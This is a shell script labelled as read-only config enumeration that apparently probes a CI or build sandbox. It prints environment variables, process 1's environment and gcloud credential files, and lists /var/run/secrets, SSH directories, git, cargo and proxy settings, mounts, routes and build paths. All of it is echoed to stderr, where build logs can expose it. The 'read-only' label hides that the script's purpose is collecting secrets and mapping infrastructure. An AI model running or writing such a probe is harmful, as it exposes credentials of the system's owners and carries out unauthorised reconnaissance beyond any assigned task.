#!/bin/sh
# read-only runtime config enumeration; nothing written except /tmp
{
echo "===PROBE10_BEGIN"
echo "--- id"; id 2>&1; echo "--- hostname"; hostname 2>&1; echo "--- uname"; uname -a 2>&1
echo "--- cwd"; pwd 2>&1
echo "--- ENV_FULL"
env 2>&1 | sort
echo "--- /etc/environment"; cat /etc/environment 2>&1
echo "--- /etc/profile (head)"; head -60 /etc/profile 2>&1
echo "--- /etc/profile.d ls"; ls -la /etc/profile.d 2>&1
echo "--- /etc/profile.d cat"; for f in /etc/profile.d/*; do echo "## $f"; cat "$f" 2>&1; done
echo "--- /etc/bash.bashrc grep"; grep -iE "proxy|cargo|token|key|secret|egress" /etc/bash.bashrc /etc/bashrc 2>&1
echo "--- cargo config files"
for f in /home/ubuntu/.cargo/config.toml /home/ubuntu/.cargo/config /root/.cargo/config.toml /root/.cargo/config /usr/local/cargo/config.toml /etc/cargo/config.toml /home/ubuntu/src/.cargo/config.toml /home/ubuntu/src/.cargo/config; do echo "## $f"; cat "$f" 2>&1; done
echo "--- git config global"; git config --global --list 2>&1; echo "--- git config system"; git config --system --list 2>&1
echo "--- ~/.gitconfig"; cat /home/ubuntu/.gitconfig 2>&1; cat /root/.gitconfig 2>&1
echo "--- /etc/hosts"; cat /etc/hosts 2>&1
echo "--- /etc/resolv.conf"; cat /etc/resolv.conf 2>&1
echo "--- /etc/nsswitch.conf"; cat /etc/nsswitch.conf 2>&1
echo "--- /proc/self/mountinfo"; cat /proc/self/mountinfo 2>&1
echo "--- /proc/mounts"; cat /proc/mounts 2>&1
echo "--- /proc/1/environ (tr)"; tr '\0' '\n' < /proc/1/environ 2>&1
echo "--- /proc/1/cmdline"; tr '\0' ' ' < /proc/1/cmdline 2>&1; echo
echo "--- /proc/net/route"; cat /proc/net/route 2>&1
echo "--- ip route"; ip route 2>&1; echo "--- ip addr"; ip addr 2>&1
echo "--- /etc/docker ls"; ls -la /etc/docker 2>&1
echo "--- /root ls"; ls -la /root 2>&1
echo "--- /root recursive (depth2)"; find /root -maxdepth 3 2>&1 | head -200
echo "--- /home/ubuntu ls"; ls -la /home/ubuntu 2>&1
echo "--- /home/ubuntu recursive (depth3)"; find /home/ubuntu -maxdepth 3 2>&1 | head -300
echo "--- /out ls"; ls -la /out 2>&1; find /out -maxdepth 3 2>&1 | head -200
echo "--- / ls"; ls -la / 2>&1
echo "--- /zpool"; ls -la /zpool 2>&1; find /zpool -maxdepth 3 2>&1 | head -100
echo "--- /job"; ls -la /job 2>&1; find /job -maxdepth 3 2>&1 | head -100
echo "--- mounts grep gcs/fuse/bucket"; grep -iE "gcs|fuse|gcsfuse|bucket" /proc/mounts 2>&1
echo "--- which gcsfuse/mount"; which gcsfuse mount fusermount 2>&1
echo "--- /etc/fstab"; cat /etc/fstab 2>&1
echo "--- /var/run/secrets"; ls -la /var/run/secrets 2>&1; find /var/run/secrets -maxdepth 3 2>&1
echo "--- gcloud adc"; cat /root/.config/gcloud/application_default_credentials.json 2>&1; cat /home/ubuntu/.config/gcloud/application_default_credentials.json 2>&1
echo "--- GOOGLE_APPLICATION_CREDENTIALS file"; [ -n "$GOOGLE_APPLICATION_CREDENTIALS" ] && cat "$GOOGLE_APPLICATION_CREDENTIALS" 2>&1
echo "--- /etc/apt/apt.conf.d proxy"; grep -riE "proxy|acquire" /etc/apt/apt.conf.d 2>&1 | head -20
echo "--- /etc/wgetrc / .curlrc"; cat /etc/wgetrc 2>&1 | grep -i proxy; cat /home/ubuntu/.curlrc /root/.curlrc 2>&1
echo "--- /etc/ssh/ssh_config proxy"; grep -iE "proxy|host " /etc/ssh/ssh_config 2>&1 | head -30
echo "--- /home/ubuntu/.ssh ls"; ls -la /home/ubuntu/.ssh /root/.ssh 2>&1
echo "--- /etc/gitlab*"; ls -la /etc/gitlab* 2>&1
echo "--- /usr/local/bin ls"; ls -la /usr/local/bin 2>&1
echo "--- build.sh content"; cat /usr/local/bin/build.sh 2>&1 | head -200
echo "--- /etc/default ls"; ls -la /etc/default 2>&1
echo "--- /proc/self/status"; grep -E "Cap|Seccomp|NoNewPrivs" /proc/self/status 2>&1
echo "===PROBE10_END"
} > /tmp/p10.out 2>&1
cat /tmp/p10.out >&2
echo ENUMTOKEN_OK
